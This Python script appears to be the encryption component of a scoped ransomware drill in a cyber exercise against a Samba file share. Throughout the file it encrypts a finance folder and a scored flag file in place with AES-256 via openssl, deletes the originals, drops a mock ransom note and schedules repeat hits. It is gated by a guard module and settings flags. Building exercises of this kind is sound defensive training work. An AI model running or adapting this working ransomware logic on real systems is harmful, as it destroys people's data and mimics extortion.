#!/usr/bin/env python3
"""Roadrunner Express: the scoped ransomware drill encryptor (samba box).

Encryption scope: the generated finance folder (/srv/samba/shared_folder/
Finance/2025/) PLUS the scored flag.txt (the file the Samba check hashes) -
the hit makes the scored check fail until recovery. Every file is replaced
with <name>.rre (AES-256-CBC via openssl, pbkdf2) and a ransom note dropped.
flag.txt goes through guard.disrupt("encrypt-in-place", ...) first (the
authorize + journal note), then the same cipher encrypts it in place.

Fire gate: guard.clock("rre-fire") - the runsheet trigger - NOT the FIRE_AT
stamp, which stays as build-time evidence. With REHITS=1 the encryption pass
re-runs every REHIT_MIN while the door (the cron trigger + the FIRE_AT stamp)
exists. Files already encrypted are skipped by the .rre marker logic, so a
re-hit is idempotent.
"""

import os
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

SHARE = "/srv/samba/shared_folder"
FOLDER = os.path.join(SHARE, "Finance", "2025")
FLAG = os.path.join(SHARE, "flag.txt")
KEY = os.path.join(os.path.dirname(guard.GUARD_ENV_PATH), "rre.key")   # next to the settings file, in this box's own etc dir
NOTE = os.path.join(FOLDER, "ROADRUNNER-README.txt")
NOTE_TEXT = """ROADRUNNER EXPRESS
These finance files are encrypted. To get them back: pay in birdseed.
Send 500 kg to the ACMEE loading dock and read the note attached to the
anvil. No second chances. - Roadrunner Express
"""
STATE = os.path.join(HERE, "rre-state.env")
FIRE_AT = os.path.join(HERE, "FIRE_AT")
CRON_TRIGGER = "/etc/cron.d/roadrunner-trigger"


def read_state():
    """rre-state.env as a flat dict; {} when missing/unreadable."""
    st = {}
    try:
        with open(STATE) as fh:
            for line in fh:
                line = line.strip()
                if line and "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    st[k.strip()] = v.strip()
    except OSError:
        pass
    return st


def write_state(st):
    """Atomically rewrite the state file (tmp + rename); runs as root."""
    tmp = STATE + ".tmp"
    try:
        with open(tmp, "w") as fh:
            for k in ("FIRED", "NEXT_REHIT"):
                if st.get(k) is not None:
                    fh.write("%s=%s\n" % (k, st[k]))
        os.replace(tmp, STATE)
    except OSError:
        try:
            os.unlink(tmp)
        except OSError:
            pass


def load_gates():
    """DESTRUCTIVE/REHITS/REHIT_MIN from the guard's settings file."""
    g = {"DESTRUCTIVE": "0", "REHITS": "0", "REHIT_MIN": "30"}
    try:
        with open(guard.GUARD_ENV_PATH) as fh:
            for line in fh:
                line = line.strip()
                if "=" in line and not line.startswith("#"):
                    k, v = line.split("=", 1)
                    if k.strip() in g:
                        g[k.strip()] = v.strip()
    except OSError:
        pass
    return g


def encrypt_file(src):
    """Encrypt one file in place with AES-256-CBC (openssl, pbkdf2). True when
    it was encrypted; False when already done (.rre exists) or the cipher
    failed. The .rre marker is what makes a re-hit idempotent."""
    dst = src + ".rre"
    if os.path.exists(dst):
        return False
    if not os.path.isfile(src):
        return False
    st = os.stat(src)
    rc = subprocess.run(["openssl", "enc", "-aes-256-cbc", "-pbkdf2",
                         "-pass", "file:" + KEY, "-in", src, "-out", dst],
                        capture_output=True).returncode
    if rc != 0 or os.path.getsize(dst) == 0:
        try:
            os.unlink(dst)
        except OSError:
            pass
        return False
    os.chown(dst, st.st_uid, st.st_gid)
    os.chmod(dst, st.st_mode)
    os.remove(src)
    return True


def encrypt():
    """The encryption pass: the finance folder, then the scored flag.txt."""
    enc = 0
    if os.path.isdir(FOLDER):
        for name in sorted(os.listdir(FOLDER)):
            src = os.path.join(FOLDER, name)
            if not os.path.isfile(src) or name.endswith(".rre") or src == NOTE:
                continue
            if encrypt_file(src):
                enc += 1
    # the scored sha256 file: authorize + journal via the guard, then encrypt
    if os.path.isfile(FLAG) and not os.path.exists(FLAG + ".rre"):
        guard.disrupt("encrypt-in-place", FLAG)
        if encrypt_file(FLAG):
            enc += 1
    if os.path.isdir(FOLDER) and not os.path.exists(NOTE):
        with open(NOTE, "w") as fh:
            fh.write(NOTE_TEXT)
        st = os.stat(FOLDER)
        os.chown(NOTE, st.st_uid, st.st_gid)
    return enc


def main():
    guard.check(path=[FOLDER, FLAG], root=SHARE, stop_flag=guard.STOP_FLAG)
    # the fire gate is the clock (the runsheet trigger), not the FIRE_AT stamp
    if not guard.fired("rre-fire"):
        return 0
    gates = load_gates()
    if gates["DESTRUCTIVE"] != "1":
        return 0                      # gate off: the guard would refuse anyway
    rehits = gates["REHITS"] == "1"
    try:
        rehit_min = int(gates["REHIT_MIN"])
    except ValueError:
        rehit_min = 30
    st = read_state()
    now = int(time.time())
    first = not st.get("FIRED")
    # the re-hit door: the cron trigger AND the FIRE_AT stamp must still exist
    door = os.path.exists(CRON_TRIGGER) and os.path.exists(FIRE_AT)
    if first or (rehits and door and now >= int(st.get("NEXT_REHIT", 0))):
        encrypt()
        st["FIRED"] = "1"
        if rehits:
            st["NEXT_REHIT"] = str(now + rehit_min * 60)
        write_state(st)
    return 0


if __name__ == "__main__":
    n = encrypt() if "--now" in sys.argv else main()
    if isinstance(n, int) and "--now" in sys.argv:
        sys.stderr.write("roadrunner: encrypted %d files\n" % n)
    sys.exit(n if isinstance(n, int) else 0)